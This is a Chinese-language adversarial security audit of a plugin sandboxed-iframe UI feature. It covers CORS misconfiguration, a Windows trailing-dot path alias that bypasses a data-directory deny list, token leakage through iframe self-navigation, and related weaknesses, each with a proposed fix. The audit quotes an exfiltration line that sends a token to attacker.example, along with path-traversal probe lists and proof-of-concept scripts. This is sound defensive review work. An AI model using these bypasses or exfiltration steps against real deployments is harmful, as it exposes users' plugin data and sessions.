# 「知拾」P5-C6 插件自定义 UI（sandbox iframe）对抗性安全审查

- 审查对象：C6 自定义界面（bundle 路径解析、HMAC 资源 token、静态服务、auth 中间件放行、C6Frame postMessage 协议、信任门、测试）
- 审查方式：逐行通读 + 只读动态验证（pytest / vitest / FastAPI TestClient / 直接调用 `plugins.c6` 原语），**未修改任何实现代码**
- 审查环境：Windows 10/11（本机桌面端是主目标平台之一）、Python 3.12、Chromium 语义
- 审查结论一句话：**C6 的 sandbox / token / 前端协议主体是扎实的，没有 P0，也没有能让 iframe 直接越出 sandbox 的 P1；但「data/ 等插件私有文件不可经 C6 读取」这条明确安全声明在 Windows 上不成立（P2-1），且 token 存在一条被 CSP 放过的外带通道（P2-2）。在这两条收口前，C6 不能按当前文档的安全声明交付。**

---

## 0. 结论速览

| 级别 | 数量 | 内容 |
|---|---|---|
| P0 | 0 | 未发现可直接读任意文件 / 伪造 token / 无会话访问其它接口 / sandbox 直接逃逸的问题 |
| P1 | 1 | **相邻问题（非 C6 代码引入）**：`main.py` CORS 通配 + `allow_credentials=True`，任意 Origin（含 `null`）被反射；同 site 的恶意页面可读走整个会话，也让泄漏的 C6 token 对任意 origin 可读 |
| P2 | 2 | P2-1 Windows 尾点目录别名绕过 `data/` 黑名单 + 根目录 bundle 的 token 授权整插件目录；P2-2 CSP 不拦 iframe 自导航外链，token 可被外带（需恶意/被篡改 bundle） |
| P3 | 12 | 防御纵深、文档与实现不一致、测试盲区、资源放大等（见下） |

**必须修（阻塞交付）**：P2-1。
**任何 LAN / 非纯同源浏览器部署前必须修**：P1-1（否则 C6 token 的“短期只读”边界会被 CORS 放大，且整个会话本身就不安全）。
**建议同批**：P2-2 的文档与 token 作用域收口、P3-1（`verify_token` 自校验）、P3-2（read 路径复核节点上限）、P3-5（所有 C6 响应补安全头）。

---

## P0

无。

---

## P1

### P1-1（相邻，非 C6 引入）CORS 反射任意 Origin + 允许凭证

- 位置：`backend/src/main.py:92-98`
  ```python
  app.add_middleware(
      CORSMiddleware,
      allow_origin_regex=".*",
      allow_credentials=True,
      allow_methods=["*"],
      allow_headers=["*"],
  )
  ```
- 触发条件：任意来源的页面（`Origin: <attacker>`，包括沙盒/`data:`/`file:` 产生的 `Origin: null`）向运行中的知拾后端发请求，即可拿到
  `Access-Control-Allow-Origin: <attacker>` + `Access-Control-Allow-Credentials: true`。
- 证据（真实 `src.main` + TestClient）：
  ```
  GET /api/v1/auth/status   Origin: null                  -> 200, ACAO=null, ACAC=true
  GET /api/v1/auth/status   Origin: http://evil.example   -> 200, ACAO=http://evil.example, ACAC=true
  OPTIONS /api/v1/plugins-ui/c6/c6-demo/index?page=demo
        Origin: http://evil.example                        -> 200, ACAO 反射, ACAC=true, methods 含 POST
  GET /api/v1/plugins-ui/c6/... Origin: http://evil.example -> 403/200 响应都带 ACAO 反射
  ```
- 影响：
  1. 会话 cookie 是 `SameSite=Lax`（`backend/src/api/auth.py:54-63`），**跨 site** 的恶意页面拿不到 cookie；但**同 site 的恶意来源**（另一个 localhost 端口、同注册域的子域、以及桌面版 `127.0.0.1:<任意端口>` 的本地页面）会被浏览器当作 same-site，Lax cookie 会随 `credentials:"include"` 的 fetch 发出，而 CORS 又允许它读响应 → **通杀全部已登录 API**。桌面端绑定 `127.0.0.1`，本机其它 web 应用/开发服务器就是同 site 攻击者。
  2. 对 C6 的直接影响：C6 static 端点是“无会话、token 即能力”，响应走同一 CORS 中间件；只要 token 被泄漏（P2-2），**任意 origin 的页面都能直接读 token 授权范围内的文件**。反过来，没有这条 CORS，泄漏 token 要读文件还得能发出并读到响应，门槛会高很多。
- 说明：这不是 C6 改动引入的问题（该配置在本次 diff 之前就存在），但它是 C6 威胁模型里“token 只在本 iframe 内有效”假设不成立的原因之一，故按 P1 列出。
- 建议修法：
  - 纯前后端同源部署（推荐）：直接删掉 CORS 中间件，或 `allow_origins` 只写部署 origin、`allow_credentials` 仅在确有跨 origin 需求时开。
  - 若必须跨 origin：显式 origin 白名单（来自配置，不要 regex `.*`），**永不放行 `null`**，不要“任意 Origin + credentials”组合。
  - 加回归测试：`Origin: null` / `http://evil.example` 不得拿到 `Access-Control-Allow-Origin`/`Allow-Credentials`。

---

## P2

### P2-1 Windows 尾点目录别名绕过 `data/` 黑名单；根目录 bundle 的 token 授权整个插件目录

- 位置：
  - `backend/src/plugins/c6.py:87`：路径段正则 `^[a-z0-9][a-z0-9._-]*` **允许段尾出现 `.`**（`data.`、`ui.` 都合法）；
  - `backend/src/plugins/c6.py:163-169`：黑名单只对**请求字符串**做精确匹配（`segments[0] in _DENY_TOP_DIRS`，`plugin.json` 等只在单段时判）；
  - `backend/src/plugins/c6.py:337-377`：`resolve_static_file` 先 `_normalize_path`，再逐段 `is_symlink`，最后 `Path.resolve(strict=True)` + `relative_to(root)`；**解析后不再复核黑名单**；
  - `backend/src/plugins/c6.py:200-208` + `backend/src/plugins/c6.py:310-312`：根目录 bundle 的 `bundle_prefix` 返回 `""`，`verify_token` 在 `prefix` 为空时**跳过前缀校验**（token 授权整个插件目录）；
  - `backend/src/plugins/c6.py:230-260`：token 的 `d` 就是 bundle 目录前缀，`d=""` 时无任何路径范围限制；
  - `backend/tests_plugins/c6-demo` 及 `backend/tests/test_plugin_c6.py:96-107`：`index.html`（根目录 bundle）是被接受的合法写法；`docs/plugins/plugin-c6-sdk.md:40` 却说“bundle 必须是子目录内的 .html”——文档与实现不一致，实现允许根目录入口。
- 触发条件：
  1. Windows（Win32 路径语义会在每一次文件系统调用前**去掉每个路径段末尾的 `.` 和空格**）；
  2. 拿到该插件的 C6 token；
  3. 插件 C6 页面使用**根目录 bundle**（`bundle = "index.html"`，代码允许、测试覆盖），或恶意插件声明 `bundle = "data./index.html"`（见下）。
- 证据（本机实测，未写盘）：
  - 字符串层：`data/words.json` 被 `normalize_static_path` 拒绝（`None`），但 `data./words.json` 被接受且 MIME=`application/json`；`data../words.json` 也通过 normalize。
  - 解析层（用真实存在的目录做只读验证）：
    ```
    c6.resolve_static_file(demo, "ui/style.css")  -> ...\c6-demo\ui\style.css
    c6.resolve_static_file(demo, "ui./style.css") -> ...\c6-demo\ui\style.css   # Win32 尾点别名
    c6.resolve_static_file(demo, "ui../style.css") -> None
    ```
  - HTTP 处理链（token → normalize → MIME → resolve → read 全走真实代码；仅把 `external.plugin_dir` 指向一个真实存在 `data/` 目录的 root、并临时把 `plugin_registry.c6_static_allowed` 置 True 来模拟“已可信插件”）：根 bundle 的 token（`d=""`），
    ```
    GET .../data/index.js   -> 404 (被 deny 挡住)
    GET .../data./index.js  -> 200 text/javascript 430B   # 实际读到 <plugin>/data/index.js
    ```
  - bundle 层同样可被绕过：`normalize_bundle_path("data./index.html")` 通过、`bundle_prefix` = `"data."`、`issue_token(...).verify_token(..., "data./secret.json")` 通过 → 一个插件（在 Windows 上）**即使不用根目录 bundle**，也可以把 C6 bundle 声明进自己的 `data/` 目录并拿到一个“限定到整个 data 目录”的 token。
- 影响：
  - 破坏了文档/代码里明确写死的 `data/` 黑名单（`c6.py:88-92`、`docs/plugins/plugin-c6-sdk.md:204`）——“C6 不服务插件数据目录”在 Windows 上不成立；
  - 根目录 bundle 的 token 本来就会授权**整个插件目录**里 6 种 MIME 的任意文件（`main.py` 注释里“只授权该目录”在 `d=""` 时不成立）；叠加尾点别名，`<plugin>/data/` 里的 `.json/.html/.js/.css/.svg/.png` 均可读。`data/` 是设备级插件数据目录（`external.plugin_data_dir` = `<plugin>/data`），历史上可能残留迁移前的用户数据、插件凭据等；
  - **范围说明（不夸大）**：C6 iframe 自己**不能**直接 fetch 读回内容（CSP `connect-src 'none'`；`<script src>` 对 `application/json` 有 nosniff 拦截；CSSOM 跨 opaque origin 读不到），所以直接利用需要“token 外带 + 外部页面读取”（P2-2 + P1-1）或 token 被泄漏。它的本质是**能力范围/防御纵深失效**，不是“iframe 内一行 JS 立刻偷到 data”。
  - `config.json` / `plugin.json` / `state.json` 仍读不到：请求 `config.json.` 时 `Path.suffix == ""` → MIME 白名单 404（已实测）。所以这条不直接等于“设置里的 API key 泄露”，但不能把安全性寄托在这种偶然的 MIME 行为上。
- 建议修法（按优先级）：
  1. **在黑名单判定上改“解析后真路径”**：`resolved = current.resolve(strict=True)` 之后取 `rel = resolved.relative_to(root_resolved)`，对 `rel.parts` 再做一次 `_DENY_TOP_DIRS` / `_DENY_TOP_FILES` 判定；这样尾点别名、junction、硬链接等得到的真实路径都会落到黑名单上。这是最稳的修法；
  2. 入口层同步收紧：`_normalize_path` 拒绝任何 `seg != seg.rstrip(". ")` 的段（或直接拒绝段尾 `.`），并同步覆盖 `normalize_bundle_path`（否则 `data./index.html` 仍能把 token 前缀设到 data 目录）；
  3. 根目录 bundle 要么禁止（与 SDK 文档统一），要么规定 `d==""` 的 token 只对入口 bundle 自身及其同目录白名单文件放行；至少不要让空前缀授权整个插件目录；
  4. 回归测试（Windows 必测）：`data/`、`data./`、`config.json.`、`ui/index.html.`、junction 到插件根、短名/大小写别名；建议在 `backend/tests_plugins/` 放一个带 `data/secret.json` 的 fixture 插件走真实 HTTP 端点。

### P2-2 CSP 不拦 iframe 自导航外链，token 可被外带（需恶意/被篡改 bundle）

- 位置：
  - `frontend/src/components/plugin/C6Frame.tsx:280-290`：`sandbox="allow-scripts"`（正确，无 `allow-same-origin`/`allow-popups`/`allow-top-navigation`）；
  - `backend/src/api/plugin_ui.py:50-76`：CSP 里有 `default-src 'none'`/`connect-src 'none'`/`frame-src 'none'`/`form-action 'none'` 等，但**没有任何限制“文档自身导航”的指令**（CSP3 的 `navigate-to` 主流浏览器未实现；sandbox 的 `allow-top-navigation` 只限制顶层，iframe 给自己导航始终允许）；
  - `backend/src/plugins/c6.py:316-324` + `backend/src/api/plugin_ui.py:173-208`：token 在 iframe 文档 URL 的路径段里；bundle JS 可读 `location.pathname`；
  - `docs/plugins/plugin-c6-sdk.md:260`：文档声称“恶意 bundle 发网络请求/外链”被 CSP 拦住——**不准确**：fetch/WebSocket/beacon 确实被 `connect-src 'none'` 挡住，但 `location.href = "https://attacker/..."`（或点击 `<a>`）能带着数据/ token 离开。
- 触发条件：bundle（= 有审核的第三方 JS，或其被供应链/本地篡改）执行
  `location.replace("https://attacker.example/#" + encodeURIComponent(location.pathname))`。
  攻击者页面随后在受害者浏览器里（token 是 bearer、不带 cookie）请求 `http://127.0.0.1:17777` + 该 URL；P1-1 的 CORS 反射让攻击者页面能**读到**响应。
- 影响：token 能力逃逸到任意第三方 origin；配合 P2-1（Windows 根 bundle / `data.` bundle），把“泄漏 token 最多看到插件静态 bundle”放大为“读到插件 data 目录里白名单 MIME 的文件”。反过来，不修 P2-1 时影响仅限插件自己的静态文件（价值有限）。这是 C6 安全模型（“token 不写日志/只读/短 TTL”当作纵深防御）的一个真实缺口。
- 建议修法：
  - **不要宣称 CSP 能阻止恶意 bundle 外带**；把 token 按“可能被外带，因此范围必须最小”来设计：修 P2-1、禁止根目录 bundle；
  - token TTL 已够短（180s），可考虑再降 + 每次打开页面重签；
  - 想进一步限制：CSP 里加 `frame-ancestors 'none'`、`X-Frame-Options: DENY`（避免 token URL 被第三方框住/复用）；`navigate-to` 目前不可依赖；
  - 若业务接受“bundle 被审核过”为前提，则在文档中明确这条残余风险，并把它作为 C6 发布审核清单的一部分（bundle review 要包含“是否有可疑跳转”）。

---

## P3

### P3-1 `verify_token` 自己不做路径规范化，安全依赖调用顺序
`backend/src/plugins/c6.py:276-313` 只检查 `rel_path` 是 `str` 和前缀 `startswith(prefix + "/")`；`data./../config.json` 这种“前缀对但含 `..`”的路径能通过 `verify_token`（实测通过）。当前唯一调用方 `backend/src/api/plugin_ui.py:228-237` **先** `normalize_static_path` 再 `verify_token`，所以现在没有洞；但这是脆弱的契约，未来加一个调用点（例如 C6 SDK v2、Range 下载）就可能变成穿越。建议 `verify_token` 内部调用 `normalize_static_path` 并对 `None` 直接拒绝。

### P3-2 读路径没有复核单页 C6 数量上限
`backend/src/plugins/pages.py:1060-1066` 的 `MAX_C6_NODES_PER_PAGE=1` 只在注册期校验；`backend/src/plugins/registry.py:638-691` 的 `_visible_pages` 对 C6 只复核信任与 bundle 存在，**不复核节点数上限**（walker 有深度上限，但数量没有）。插件可以在 `register()` 返回后直接改写 `api.pages`（插件 Python 有进程内权限），塞入 N 个 c6 节点；前端 `PluginLayoutRenderer.tsx:795-809` 会按节点逐个渲染 `C6Frame`，每个都签发 token + 建 iframe → 宿主 DoS/卡死。建议读路径对 `count_c6_nodes`/`count_host_nodes`/`count_dynamic_nodes` 再夹一次，超限整页降级。

### P3-3 未登录即可通过 403 文案区分“插件存在且可信且启用 C6”
`backend/src/api/plugin_ui.py:226-227`（插件级门失败）与 `235-237`（token 失败）都返回 403，但 `detail` 不同。无会话攻击者可枚举插件 id，判断某插件是否**已加载 + 有 ui_c6 + 在 verified/official 信任级别**。信息价值不高（插件列表本需登录），但属于不必要的信息暴露。建议插件级门也返回统一文案，或统一成 404。

### P3-4 C6 成功响应有完整安全头，失败响应没有
`backend/src/api/plugin_ui.py:247-261` 的 `Cache-Control: no-store`、CSP、`X-Content-Type-Options`、`Referrer-Policy` 只加在 200 上；token 在 URL 里的 403/404 走 FastAPI 默认响应，没有 `no-store`，也没有 `frame-ancestors`/XFO。共享缓存（反向代理）对带 token 的 404 是否缓存取决于实现，属于深度防御问题。建议用中间件/异常处理器给 `/api/v1/plugins-ui/c6/` 前缀的所有响应统一补头，并给 C6 资源加 `frame-ancestors 'none'`（配合 `X-Frame-Options: DENY`）。

### P3-5 静态端点无 Range/限速/内存上限，可被放大
`backend/src/api/plugin_ui.py:241-246`：`stat().st_size > 4MB` 后 `read_bytes()` 整文件进内存，Range 请求被忽略（返回 200 全量）。持有 token 的 iframe（或拿到 token 的人）可以循环请求 4MB 文件制造内存/CPU 压力；token 不是一次性，180s 内可无限重放。建议：支持 Range/流式返回、加每 token/每 IP 的轻量限速，至少在反代层限流。

### P3-6 token 生命周期与文档描述不一致
`backend/src/plugins/c6.py:94-95` 的 `_SECRET` 是**进程级**的，`backend/src/plugins/registry.py:1649-1695` 的 `reload()` 不会轮换它 → 文档 `docs/plugins/plugin-c6-sdk.md:189` 的“插件 reload 后旧 token 失效”是**假的**（服务重启才失效）。另外 token 不绑定会话，登出不会撤销，180s 内可重放。影响很小（只读、短 TTL），但文档和安全声明要对齐：要么 `reload()` 时重置 `_SECRET`（会让在途 iframe 子资源 403，需要评估 UX），要么改文档。

### P3-7 信任门是“策略”不是“安全边界”，且 manifest 权限未校验
- `backend/src/plugins/api.py:109-124` 的 `api.c6_trusted`/`api.official` 是普通可变属性，插件在 `register()` 里执行 `api.c6_trusted = True`（或 `api.official = True`）即可让 `registry.py:498-502` 的 `_c6_trusted` 返回真；`api.pages.append(...)` 也能绕过 `api.page()` 的信任门（读路径仍会看 `_c6_trusted`，但已被篡改）。**任何被安装的插件 Python 本来就有进程内任意代码执行权，所以这不是新增攻击面，但意味着“不可信插件不能跑 C6 JS”只对“守规矩的插件”成立**，文档 §6 不应把它写成安全边界；真正的边界是 iframe sandbox。
- 相关：`backend/src/plugins/external.py:377-379` 明确“permissions 只做展示，不做限制”，而 `backend/src/plugins/api.py:161-163` 的 `has_permission` 接受 `"*"` → 外部插件 manifest 写 `"permissions": ["*"]` 即拥有全部权限（`plugin_data`/`storage:write`/`kb:read`/`network`…）。对 C6 而言 `ui_c6` 权限门因此是空的，实际只剩信任门；但其它权限门（数据/网络）也被绕开，建议把 permissions 校验到 `ALL_PERMISSIONS` 白名单，并把 `"*"` 限定为内置插件。
- 建议：把 `c6_trusted`/`official` 改成不可由插件改写的私有状态，或每次从 registry 台账重新计算；补测试：插件篡改 `api.c6_trusted = True` 后仍不能签发 C6 token。

### P3-8 verified/official 只在校验安装时成立，运行期不重校验
`backend/src/plugins/external.py:771-809`（`trust_of`）只读安装台账里的 sha256/trust 标记；加载/签发 token 时不再对安装目录做哈希校验。安装目录是用户可写的 `storage/plugins/<id>`，同用户进程（或另一个有写权限的插件 Python）可以在“审核通过 → 用户打开 C6 页面”之间替换 `ui/*.html/js`，仍被当作 verified 服务。建议至少文档明确“verified 是安装时校验”；更进一步在加载前重算关键文件哈希，或把 C6 bundle 纳入台账哈希。

### P3-9 前端 postMessage 处理有小问题（不构成越权）
- `frontend/src/components/plugin/C6Frame.tsx:217-253` 的 source 校验是正确的（`event.source === iframe.contentWindow`），未知 type 忽略、高度夹取、toast 净化、卸载移除监听都实现正确；
- 但 iframe 被 bundle 自导航到外站后，**同一 `contentWindow` 发来的 `c6.ready/resize/toast` 仍会被接受**（外站可影响高度/弹 toast，均为表现层）；`c6.resize`/`c6.toast` 无节流，恶意 bundle 可高频 setState 造成宿主重渲染压力；`postMessage` 的结构化克隆对超大 payload 无上限（可被 iframe 用来打宿主内存）。
- 建议：resize 做 100ms 节流、对 `event.data` 先做类型/尺寸上限检查（例如只取 `height`/`message` 两个标量再丢弃原对象）、文档注明“导航后消息仍被接受、影响仅表现层”。

### P3-10 文档与实现不一致（易误导审核/后续开发）
1. `docs/plugins/plugin-c6-sdk.md:189`：插件 reload 后 token 不失效（见 P3-6）。
2. `docs/plugins/plugin-c6-sdk.md:40`：说 bundle 必须在子目录，实际 `index.html` 根目录入口被测试接受（正是 P2-1 的危险形态）。
3. `docs/plugins/plugin-c6-sdk.md:203`：说“插件/路径不可用 404，token 问题 403”，实际插件级门返回 403（`backend/src/api/plugin_ui.py:226-227`）。
4. `docs/plugins/plugin-c6-sdk.md:260`：说恶意 bundle 外链被 CSP 拦住，实际自导航外链不被拦（P2-2）。
5. `docs/plugins/plugin-c6-sdk.md:263`：“token 不写日志”——仅覆盖进程内 `uvicorn.access` 过滤器（见 P3-11）。

### P3-11 token 日志脱敏只覆盖进程内 uvicorn.access
`backend/src/main.py:429-465` 的过滤器只挂在 `uvicorn.access` logger（实测 format/args 都能正确脱敏）。若生产环境在 Caddy/nginx/其它反代层开了 access log，完整 URL 里的 token 会进反代日志；容器/平台日志同理。文档“任何日志里都不出现 token”应改成“应用进程内 access log 不出现”；部署清单里补一条“反代不要记录 query/path 或对 `/api/v1/plugins-ui/c6/` 做脱敏”。

### P3-12 `create_c6_index` 对插件运行期改写的畸形 layout 会 500
`backend/src/api/plugin_ui.py:196-207`：`int(node.get("height") or c6.DEFAULT_HEIGHT)`，若插件在注册后把 `api.pages` 里的 c6 节点 height 改成 `"abc"`/对象，`int()` 抛 `ValueError` → 500（不是越权，但插件可控 500 噪音）。建议 try/except 兜底成默认值或 404。

---

## 已排除 / 误报

以下项本轮做了针对性验证，**未发现可利用问题**（按攻击面逐条列出，便于 reviewer 复核）：

1. **auth_guard 放行越权到其它接口：不成立。**
   实测无会话请求：
   ```
   401  GET /api/v1/plugins-ui/c6/../pages
   404  GET /api/v1/plugins-ui/c6/%2e%2e/pages
   403  GET /api/v1/plugins-ui/c6/..%2f..%2fapi%2fv1%2fplugins-ui%2fpages   (进入 C6 handler 后被插件门 403)
   403  GET /api/v1/plugins-ui/c6/x/..%2f..%2fplugins-ui%2fpages
   404  GET /api/v1/plugins-ui/c6/%2f..%2fauth%2fstatus
   404  GET /api/v1/plugins-ui/c6//../auth/status
   401  GET /api/v1/plugins-ui/c6/./../auth/status
   401  GET /api/v1/PLUGINS-UI/c6/x/y/z
   403  GET /api/v1/plugins-ui/c6/pages/demo/x
   404  GET /api/v1/plugins-ui/c6/;x/../auth/status
   401  GET /api/v1/plugins-ui/c6/../../api/v1/plugins-ui/pages
   401  HEAD /api/v1/plugins-ui/c6/...（只放行 GET，HEAD/POST/PUT 仍 401/405）
   ```
   `GET //api/v1/plugins-ui/pages` 返回 200 是 **SPA fallback 的 index.html**（auth guard 因路径不以 `/api/v1` 开头而跳过、spa 兜底返回前端首页），不是 pages 数据；且 spa fallback 有 `relative_to(frontend_dist)` 防穿越。结论：前缀放行只可能是 C6 handler 或 404，碰不到其它 `/api/v1` 逻辑。
2. **token 伪造/篡改/跨插件/跨 bundle 目录/过期：不成立。** HMAC-SHA256 + `compare_digest`（`c6.py:287-289`）、payload 版本/plugin/前缀/过期全查（`294-312`）、严格 canonical base64url（`215-227`）；89 个后端测试覆盖。
3. **路径穿越（`%2e%2e`、`..`、绝对路径、UNC、反斜杠、盘符、ADS `::`、NUL、`?`/`#`、大写、非 ASCII、NFC/NFD、全角、零宽）：不成立。** `_normalize_path`（`c6.py:121-170`）显式拒绝 + 正则白名单双保险；`%2e%2e` 测试 `backend/tests/test_plugin_c6.py:544-551`。**例外是 P2-1 的 Windows 尾点别名，已在 P2 单列。**
4. **符号链接逃逸：不成立（但 Windows 覆盖不足，见测试盲区）。** `c6.py:346-371` 逐段 `is_symlink` + 根目录符号链接检查 + `resolve(strict=True)` 后 `relative_to(root_resolved)`；插件目录内 junction 由 `resolve` 解到真实路径后同样会被 `relative_to` 拦。硬链接不覆盖（但创建硬链接需要同用户写权限，且插件 Python 本就能直接读，不构成新边界）。
5. **`config.json` / `plugin.json` / `state.json` 经 C6 读取：当前不成立。** 精确路径被 `_DENY_TOP_FILES` 拒绝；尾点别名 `config.json.` 的 `Path.suffix == ""` → MIME 白名单 404（已实测）；`data/` 是 P2-1 的例外。
6. **iframe 直接 fetch 宿主 API：不成立。** opaque origin（无 `allow-same-origin`）+ CSP `connect-src 'none'`；即使自导航到无 CSP 的同源/`data:` 文档，sandbox 标记仍在、opaque origin 依旧，Chromium/WebKit 对 sandbox 文档的请求不发送 `SameSite=Strict/Lax` 会话 cookie（[Google 说明](https://privacysandbox.google.com/blog/sandbox-allow-same-site-none-cookies)、[WebKit bug 322867](https://www2.webkit.org/show_bug.cgi?id=322867)），会话接口仍 401。`Origin: null` + CORS 反射只能读**未登录**接口（如 `/api/v1/auth/status`），value 很低；`config.json`/用户数据仍需会话或 token。
7. **postMessage 伪造：不成立。** `C6Frame.tsx:217-253` 只认 `event.source === iframe.contentWindow`，只认 3 种 type，高度夹取 `[120,2000]`，toast 净化+截断，未知消息忽略；其它窗口/父窗口消息无法伪造 `source`。前后端测试都覆盖。
8. **token 进日志/Referer/响应头：应用层不成立。** `uvicorn.access` 过滤器实测生效；iframe 响应带 `Referrer-Policy: no-referrer`，iframe 元素 `referrerPolicy="no-referrer"`；`c6.index` 响应 `Cache-Control: no-store`；token 不在任何响应头里（在 body 的 url/token 字段，设计如此）。残余风险见 P3-4/P3-11。
9. **对 `c6.index` 的 CSRF：不成立。** 该端点是 POST；auth 中间件对写操作有 Origin/Host 同源校验；跨 site 浏览器不发 `SameSite=Lax` cookie；响应即使被读也需要 CORS（跨 site 无 cookie 只会 401）。
10. **静态服务的 MIME 嗅探 / Content-Type 可控：不成立。** 6 种扩展名白名单 + 固定 `Content-Type` + `X-Content-Type-Options: nosniff`（`plugin_ui.py:231-254`）；`application/json` 当脚本加载会被 nosniff 拦。
11. **缓存/token 复用窗口：可接受。** `no-store`（200）；token 可重放是“短期只读能力”的既定语义，180s 内重放不构成新风险（除 P3-5 资源放大）。
12. **停用/卸载/信任降级后静态服务不收敛：不成立。** `detach_plugin`（`registry.py:1513-1537`）先 `_apis.pop` 再 `close`，之后 `c6_static_allowed` 返回 False → 403；`reload()` 信任级别重算，测试 `test_static_403_when_plugin_not_trusted` 覆盖 reload+downgrade 场景。
13. **cookie / localStorage / 宿主 DOM 读取：不成立。** `sandbox="allow-scripts"`（C6Frame.tsx:284）+ 响应级 CSP `sandbox allow-scripts`（plugin_ui.py:66-76）双保险；无 `allow-same-origin`、无 `allow-popups`、无 `allow-forms`、无 `allow-top-navigation`。
14. **`_request_origin` 的 Header 注入：不成立。** `_ORIGIN_RE`（`plugin_ui.py:39`）只允许 `[A-Za-z0-9.\-:\[\]]`，引号/分号/空白/CRLF 均被拒；只存在 DNS rebinding 一类理论场景，不是 C6 自身问题。
15. **`Range` 请求：不构成漏洞。** 端点忽略 Range、返回 200 全量；是功能缺失（已列入 P3-5 的放大风险），不是越权。
16. **一页多个 iframe：注册期不成立。** `pages.py:1060-1066` 限制每页 1 个 C6；读路径缺口见 P3-2。

---

## 测试覆盖与盲区

本轮只读验证结果：

```
pytest backend/tests/test_plugin_c6.py            89 passed, 1 skipped
pytest 相关插件套件（pages/host_ui/registry/ui_concurrency/permissions/p15） 123 passed
vitest frontend/src/components/plugin/C6Frame.test.tsx  10 passed
```

盲区（建议补测，优先级从高到低）：

1. **Windows 尾点/短名/大小写/`config.json.` 测试缺失**——现有 `test_static_404_for_bad_path_or_mime` 只传字符串，没有真实 `data/` fixture，也没有 Windows 语义回归；P2-1 正是这样漏掉的。
2. **符号链接测试在 Windows 被 skip**（`test_plugin_c6.py:589`，实测输出 `SKIPPED ... 当前环境不允许创建符号链接`）。而 Windows 是桌面版主平台；应补 **junction**（`mklink /J` 不需要管理员）测试，以及“插件根是 junction”的用例。
3. **`data/`、`config.json`、`plugin.json` 没有端到端 403/404 测试**（只有 `normalize_static_path` 单测）。建议在 `backend/tests_plugins/` 放一个带 `data/secret.json` 的 C6 fixture 插件，走真实 `main.py` app + 会话 + token。
4. **auth guard 的编码/前缀变体没有测试**。现有 `test_main_other_api_without_session_still_401` 只测了普通路径；建议参数化：`..`、`%2e%2e`、`..%2f`、`//`、`;`、大小写、HEAD/POST。
5. **`verify_token` 的“未来过期上限”分支未测**（`c6.py:307-309` 需要构造一个 `e` 远超上限的合法签名 token 才能命中；测试里可 monkeypatch/临时替换 `c6._SECRET` 或抽出 `_sign` 辅助函数来覆盖）。
6. **4MB 上限、Range、并发**没有测试。
7. **CSP/响应头没有测试错误响应**（403/404 缺 no-store/frame-ancestors）。
8. **前端只测 jsdom 行为**：真实浏览器的 opaque origin、iframe 自导航、Referrer 行为、`sandbox` 拦截 popup/form 均未用 Playwright 验证（仓库有 playwright 痕迹，可加一条 e2e：C6 demo 页 → 断言 iframe origin 为 opaque、`document.cookie`/localStorage 不可用、父窗口变量不可读）。

---

## 交付结论

**C6 能否交付：可以交付，但不能按当前文档的安全声明无条件交付。**

- C6 的**核心安全边界成立**：opaque-origin sandbox、短期 HMAC token、路径白名单/MIME 白名单、前端 postMessage source 校验、auth guard 前缀放行范围、停用立即 403——这些都没有 P0/P1 级问题，设计方向正确，89+10 测试覆盖了主要攻击面。
- **合并前必须修（阻塞）**：
  1. **P2-1**：把 `data/` 等黑名单改为在 **resolve 后的真实路径**上复核，并在入口拒绝尾点段；同时收口根目录 bundle 的 token 范围（或按 SDK 文档禁止根 bundle）。否则“C6 不读插件 data”是虚假安全声明，且 Windows 桌面端首当其冲。
- **任何非纯同源 / LAN / 公网浏览器部署前必须修**：
  2. **P1-1**：CORS 不能“任意 Origin + credentials”。这条是存量问题，但它让泄漏 token 变成任意 origin 可读、让整个会话面对同 site 恶意页面失守；C6 上线会扩大暴露面。
- **强烈建议同批处理**：P2-2 的文档与 token 范围收口、P3-1（`verify_token` 自归一化）、P3-5（所有 C6 响应统一安全头 + 限速）、P3-7（信任门/权限模型措辞与实现）、P3-10（文档修正）、P3 的测试盲区 1–4。
- 若只修 P2-1 就交付，可以接受 P2-2/P3 作为已知残余风险，但必须在 `docs/plugins/plugin-c6-sdk.md` §6 如实写明：**CSP 不阻止 iframe 自导航外带 token；verified 是安装时校验；data/ 黑名单在 Windows 上刚修复，需回归测试守护。**

---

## 附录：本轮复现命令（只读）

```powershell
# 1) 后端 C6 测试（89 passed, 1 skipped）
cd backend
..\.venv\Scripts\python.exe -m pytest tests/test_plugin_c6.py -q -rs

# 2) 前端 C6Frame 测试（10 passed）
cd frontend
& .\node_modules\.bin\vitest.cmd run src/components/plugin/C6Frame.test.tsx

# 3) auth guard 前缀变体探测（无会话）
cd backend
..\.venv\Scripts\python.exe -c "
from fastapi.testclient import TestClient
from src.main import app
c = TestClient(app)
for u in ['/api/v1/plugins-ui/c6/../pages','/api/v1/plugins-ui/c6/%2e%2e/pages',
          '/api/v1/plugins-ui/c6/..%2f..%2fapi%2fv1%2fplugins-ui%2fpages',
          '/api/v1/plugins-ui/c6/./../auth/status','//api/v1/plugins-ui/pages']:
    r=c.get(u, follow_redirects=False); print(r.status_code, u)
"

# 4) CORS 反射（实测 Origin:null 也被反射 + credentials）
#    同上 TestClient，GET /api/v1/auth/status，headers={'Origin':'null'}

# 5) Windows 尾点别名 + deny 绕过（只读，用仓库里已有目录模拟插件根）
cd backend
..\.venv\Scripts\python.exe -c "
from pathlib import Path
from src.plugins import c6, external
root = Path('D:/development/projects/zhishi/.build-deps/node_modules/resedit/dist').resolve()
external.plugin_dir = lambda pid: root
print(c6.normalize_static_path('data/index.js'))   # None（被 deny）
tok,_ = c6.issue_token('c6-demo','index.html')      # 根 bundle -> d=''
print(c6.resolve_static_file('c6-demo','data./index.js'))  # 真实解析到 data/index.js
# 把 plugin_registry.c6_static_allowed 临时置 True + 挂真实 router，即可得到
#   data/index.js -> 404, data./index.js -> 200 text/javascript
"
```

> 说明：以上动态验证只读仓库与已有文件；P2-1 的 HTTP 级演示把 `external.plugin_dir` 指向了一个包含真实 `data/` 目录的既有路径并临时放行插件门，**normalize → MIME → token → resolve → 读取** 的处理链全部是真实实现，未创建/修改任何文件。
